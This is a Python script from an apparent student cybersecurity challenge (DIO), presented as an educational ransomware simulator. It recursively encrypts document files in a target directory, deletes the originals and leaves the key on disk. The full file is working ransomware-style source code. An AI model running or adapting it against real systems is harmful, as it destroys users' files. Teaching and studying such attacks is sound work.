"""
encrypter.py — Simulador de Criptografia (Ransomware Educacional)
=================================================================
AVISO: Este script foi desenvolvido EXCLUSIVAMENTE para fins educacionais,
como parte de um desafio de Cybersecurity da DIO. NÃO utilize em sistemas
reais ou sem autorização explícita do proprietário dos dados.

Autor: Ricardo (Desafio DIO — Cybersecurity)
Algoritmo: Criptografia simétrica via Fernet (AES-128-CBC + HMAC-SHA256)
"""

import os
import sys
from pathlib import Path
from cryptography.fernet import Fernet


# --------------------------------------------------------------------------- #
#  CONFIGURAÇÕES
# --------------------------------------------------------------------------- #
TARGET_EXTENSIONS = [".txt", ".pdf", ".docx", ".xlsx", ".csv", ".json"]
KEY_FILENAME       = "ransomware.key"
ENCRYPTED_SUFFIX   = ".encrypted"


# --------------------------------------------------------------------------- #
#  GERAÇÃO E SALVAMENTO DA CHAVE
# --------------------------------------------------------------------------- #
def generate_key() -> bytes:
    """Gera uma chave Fernet de 256 bits e salva no disco."""
    key = Fernet.generate_key()
    with open(KEY_FILENAME, "wb") as key_file:
        key_file.write(key)
    print(f"[+] Chave criptográfica gerada e salva em: {KEY_FILENAME}")
    print(f"    ⚠  GUARDE essa chave! Sem ela a descriptografia é impossível.\n")
    return key


# --------------------------------------------------------------------------- #
#  CRIPTOGRAFIA DE UM ÚNICO ARQUIVO
# --------------------------------------------------------------------------- #
def encrypt_file(filepath: Path, fernet: Fernet) -> None:
    """Lê o arquivo original, criptografa e o substitui pela versão cifrada."""
    try:
        with open(filepath, "rb") as f:
            original_data = f.read()

        encrypted_data = fernet.encrypt(original_data)

        encrypted_path = filepath.with_suffix(filepath.suffix + ENCRYPTED_SUFFIX)
        with open(encrypted_path, "wb") as f:
            f.write(encrypted_data)

        # Remove o arquivo original após a criptografia
        os.remove(filepath)

        print(f"  [✓] Criptografado: {filepath.name}  →  {encrypted_path.name}")

    except PermissionError:
        print(f"  [✗] Sem permissão para acessar: {filepath}")
    except Exception as e:
        print(f"  [✗] Erro ao processar {filepath}: {e}")


# --------------------------------------------------------------------------- #
#  VARREDURA E CRIPTOGRAFIA DO DIRETÓRIO ALVO
# --------------------------------------------------------------------------- #
def encrypt_directory(target_dir: str = ".") -> None:
    """Varre o diretório alvo e criptografa todos os arquivos elegíveis."""
    target_path = Path(target_dir).resolve()

    if not target_path.is_dir():
        print(f"[ERRO] Diretório não encontrado: {target_path}")
        sys.exit(1)

    print(f"[*] Diretório alvo : {target_path}")
    print(f"[*] Extensões alvo : {', '.join(TARGET_EXTENSIONS)}\n")

    key    = generate_key()
    fernet = Fernet(key)

    files_found     = 0
    files_encrypted = 0

    for file in target_path.rglob("*"):
        # Ignora a própria chave e arquivos já criptografados
        if file.name == KEY_FILENAME or file.suffix == ENCRYPTED_SUFFIX:
            continue
        if file.is_file() and file.suffix.lower() in TARGET_EXTENSIONS:
            files_found += 1
            encrypt_file(file, fernet)
            files_encrypted += 1

    print(f"\n{'='*55}")
    print(f"  Arquivos encontrados  : {files_found}")
    print(f"  Arquivos criptografados: {files_encrypted}")
    print(f"{'='*55}")

    if files_encrypted > 0:
        print("\n  🔒 Seus arquivos foram criptografados.")
        print(f"  Para recuperá-los, execute o decrypter.py com a")
        print(f"  chave salva em '{KEY_FILENAME}'.\n")
    else:
        print("\n  Nenhum arquivo elegível encontrado no diretório.\n")


# --------------------------------------------------------------------------- #
#  PONTO DE ENTRADA
# --------------------------------------------------------------------------- #
if __name__ == "__main__":
    print("=" * 55)
    print("  SIMULADOR DE RANSOMWARE — Fins Educacionais")
    print("  DIO | Desafio Cybersecurity")
    print("=" * 55 + "\n")

    # Aceita um diretório como argumento opcional; padrão: diretório atual
    target = sys.argv[1] if len(sys.argv) > 1 else "."
    encrypt_directory(target)
